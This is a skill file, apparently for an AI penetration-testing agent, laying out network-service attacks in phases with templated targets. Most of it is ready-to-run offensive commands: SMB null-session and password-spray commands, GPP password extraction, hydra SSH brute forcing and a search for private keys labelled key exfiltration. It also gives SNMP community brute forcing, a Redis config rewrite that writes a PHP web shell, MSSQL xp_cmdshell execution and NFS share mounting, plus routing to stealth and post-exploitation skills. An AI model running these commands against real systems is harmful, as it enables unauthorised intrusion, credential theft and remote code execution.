---
name: network-services
description: Network attacks — port discovery, service fingerprinting, protocol-specific exploitation, credential access, and lateral-movement preparation. Load for infrastructure, port, or service testing.
---
# SKILL: network-services
SCOPE: Port discovery → service fingerprinting → protocol-specific exploitation
       → credential access → lateral movement preparation.
Load this skill when TARGET is an IP/CIDR or when non-web ports are in scope.

---
## PHASE 0 — PORT DISCOVERY

Fast TCP sweep (all ports, rate-limited):
  naabu -host {{TARGET}} -p - -rate 1000 -o /tmp/ports.txt -silent
  nmap -p$(cat /tmp/ports.txt | tr '\n' ',') -sV -sC --open -T3 -oN /tmp/nmap_svc.txt {{TARGET}}

UDP top-20 only (slow — use sparingly under stealth):
  nmap -sU --top-ports 20 -T3 {{TARGET}}

---
## PHASE 1 — SERVICE TRIAGE MATRIX

| Port(s)      | Protocol   | Priority Action                              |
|--------------|------------|----------------------------------------------|
| 22           | SSH        | Version check CVE; try default/leaked creds  |
| 21           | FTP        | Anonymous login; version → searchsploit      |
| 25,587,465   | SMTP       | VRFY/EXPN enum; relay test; auth spray       |
| 80,443,8080  | HTTP/S     | Pass to web skills / pentest agent           |
| 139,445      | SMB        | Null session; version; EternalBlue check     |
| 389,636      | LDAP/S     | Anonymous bind; domain dump                  |
| 88           | Kerberos   | AS-REP roasting if user list known           |
| 135,593      | MSRPC/DCOM | Domain? → AD skill; local → privesc          |
| 3389         | RDP        | BlueKeep scan; NLA check; spray (NOISE≥mod)  |
| 5985,5986    | WinRM      | evil-winrm with any cred pair                |
| 1433         | MSSQL      | sa default; xp_cmdshell if sa               |
| 3306         | MySQL      | root no-auth; FILE priv check                |
| 5432         | PostgreSQL | Trust auth check; COPY TO/FROM               |
| 6379         | Redis      | No-auth RCE; config rewrite                  |
| 27017        | MongoDB    | No-auth DB dump                              |
| 9200,9300    | Elastic    | No-auth index dump                           |
| 161/udp      | SNMP       | Community string brute; v1/v2c info dump     |
| 2049         | NFS        | showmount; mount world-readable share        |
| 23           | Telnet     | Default creds; cleartext capture             |
| 8443,9090    | Alt-HTTPS  | Admin panels; Tomcat manager; Kubernetes     |

---
## PHASE 2 — PROTOCOL ATTACKS

### SMB (445)
Null session check:
  netexec smb {{TARGET}} -u '' -p ''
  smbclient -L //{{TARGET}}/ -N

Version + vuln scan:
  nmap -p 445 --script smb-vuln-ms17-010,smb-vuln-cve-2020-0796 {{TARGET}}

Share enumeration:
  netexec smb {{TARGET}} -u {{USER}} -p {{PASS}} --shares
  smbclient //{{TARGET}}/{{SHARE}} -U {{USER}}%{{PASS}}

Password spray (read lockout policy FIRST):
  netexec smb {{TARGET}} --pass-pol       # read threshold
  netexec smb {{TARGET}} -u users.txt -p 'Password1' --no-bruteforce

GPP passwords (requires share access):
  netexec smb {{TARGET}} -u {{USER}} -p {{PASS}} -M gpp_password

### SSH (22)
Default/leaked creds:
  hydra -l {{USER}} -P /opt/batitong/wordlists/passwords-top100.txt \
        ssh://{{TARGET}} -t 4 -W 3

Key exfil after foothold:
  find / -name "id_rsa" -name "*.pem" 2>/dev/null | head -20

### SNMP (161/udp)
Community brute (fast):
  onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt {{TARGET}}
  snmpwalk -v2c -c public {{TARGET}} 1.3.6.1.2.1.1     # sysDescr
  snmpwalk -v2c -c public {{TARGET}} 1.3.6.1.4.1.77.1.2.25  # Windows users

### Redis (6379)
  redis-cli -h {{TARGET}} ping
  redis-cli -h {{TARGET}} config get *
  redis-cli -h {{TARGET}} config set dir /tmp
  redis-cli -h {{TARGET}} config set dbfilename shell.php
  redis-cli -h {{TARGET}} set x '<?php system($_GET["cmd"]); ?>'
  redis-cli -h {{TARGET}} bgsave

### MSSQL (1433)
  netexec mssql {{TARGET}} -u sa -p '' --local-auth
  netexec mssql {{TARGET}} -u {{USER}} -p {{PASS}} -q "SELECT @@version"
  netexec mssql {{TARGET}} -u {{USER}} -p {{PASS}} -x "whoami"  # xp_cmdshell

### NFS (2049)
  showmount -e {{TARGET}}
  mount -t nfs {{TARGET}}:/share /mnt/nfs
  ls -la /mnt/nfs/

---
## PHASE 3 — NUCLEI SERVICE SCANS

Always scope to specific service + port:
  echo "{{TARGET}}:{{PORT}}" | nuclei -duc -rl 10 -c 5 -timeout 8 \
       -tags network,cve,default-login -severity medium,high,critical -vv 2>&1

---
## ROUTING
- Domain/AD indicators → load active-directory/SKILL.md
- Creds obtained → load post-exploitation/SKILL.md
- Port 80/443/8080/8443 → web skills / pentest agent
- EDR/AV detected → load opsec-stealth/SKILL.md
- Always finish → finding-qualification/SKILL.md
